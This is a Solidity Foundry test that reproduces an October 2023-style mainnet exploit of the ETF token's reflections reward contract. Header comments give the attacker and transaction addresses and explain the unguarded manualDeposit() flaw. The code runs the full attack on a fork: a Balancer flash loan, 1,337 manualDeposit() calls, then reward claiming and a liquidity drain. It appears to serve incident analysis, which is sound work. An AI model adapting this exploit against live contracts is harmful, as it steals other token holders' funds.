// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~0.76 WETH (the attacker's profit; ETFreflections lost 40.96 of its 41.28 ETF/WETH LP)
// Attacker : https://etherscan.io/address/0xfbc369359ab4a0455ad1ac71ff5077b78af5d965
// Attack Contract : https://etherscan.io/address/0x60ac184a6b19e7cf859976c26462a224c6c4b34e
// Vulnerable Contract : https://etherscan.io/address/0x667210a731447f8b385e068205759be2311b86d4
// Attack Tx : https://etherscan.io/tx/0x7de52aae3dc4b3aaf4560be21d6b88b5b08321d52632c2bee3af0344fbabe0a8

// @Info
// Vulnerable Contract Code : https://etherscan.io/address/0x667210a731447f8b385e068205759be2311b86d4#code (manualDeposit)
// Reward contract (holds the LP) : https://etherscan.io/address/0x2899f707687455efbb33e6129ff2547acd4adbc6#code

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133171189518680168
//
// ETF ("ETF The Token") pays its holders in ETF/WETH LP through ETFreflections, where a holder's share is its ETF
// balance. ETF.manualDeposit() has no access control and calls ETFreflections.deposit(amount) with the token
// contract's whole LP balance, but moves no LP: deposit() only raises dividendsPerShare by amount * 1e36 /
// totalShares. Every call therefore credits each shareholder with LP that was never deposited. The attacker
// flash-borrows 0.5 WETH from Balancer, buys ETF, calls manualDeposit() 1,337 times so that its credited rewards
// reach the LP the reward contract holds, takes that LP with getRewards(), removes the liquidity and sells the ETF
// back. The LP taken was the unpaid rewards of the other holders. The profit equals the attack transaction's to the
// wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IETF is IERC20 {
    function manualDeposit() external;
    function getRewards() external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IUniswapV2Router {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256);
}

contract ETF_exp is BaseTestWithBalanceLog {
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IETF constant ETF = IETF(0x667210a731447F8B385e068205759BE2311b86d4);
    IERC20 constant LP = IERC20(0x7626367d028B969A7930C28eE3AE18B20E83ecda);
    address constant REFLECTIONS = 0x2899f707687455eFBb33e6129fF2547acD4aDBC6;
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    IUniswapV2Router constant ROUTER = IUniswapV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

    uint256 constant LOAN = 0.5 ether;
    uint256 constant CALLS = 1337;

    function setUp() public {
        vm.createSelectFork("mainnet", 18_386_898 - 1);
        fundingToken = address(WETH);
        vm.label(address(WETH), "WETH");
        vm.label(address(ETF), "ETF");
        vm.label(address(LP), "ETF/WETH LP");
        vm.label(REFLECTIONS, "ETFreflections");
        vm.label(address(BALANCER), "BalancerVault");
        vm.label(address(ROUTER), "UniswapV2Router");
    }

    function testExploit() public balanceLog {
        uint256 wethBefore = WETH.balanceOf(address(this));
        uint256 reflLp = LP.balanceOf(REFLECTIONS);

        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = LOAN;
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        uint256 profit = WETH.balanceOf(address(this)) - wethBefore;
        emit log_named_decimal_uint("ETFreflections LP before", reflLp, 18);
        emit log_named_decimal_uint("ETFreflections LP after", LP.balanceOf(REFLECTIONS), 18);
        emit log_named_decimal_uint("attacker WETH profit", profit, 18);
        assertEq(profit, 760_889_769_503_966_189);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory fees, bytes memory) external {
        WETH.approve(address(ROUTER), type(uint256).max);
        ETF.approve(address(ROUTER), type(uint256).max);
        LP.approve(address(ROUTER), type(uint256).max);

        // 1. Buy ETF: the buyer's reward share is its ETF balance.
        swap(address(WETH), address(ETF), LOAN);

        // 2. Each call raises dividendsPerShare as if the token's LP balance had been deposited again.
        for (uint256 i; i < CALLS; i++) {
            ETF.manualDeposit();
        }

        // 3. Claim the credited LP, remove the liquidity, sell the ETF back.
        ETF.getRewards();
        ROUTER.removeLiquidity(
            address(ETF), address(WETH), LP.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        swap(address(ETF), address(WETH), ETF.balanceOf(address(this)));

        WETH.transfer(address(BALANCER), amounts[0] + fees[0]);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
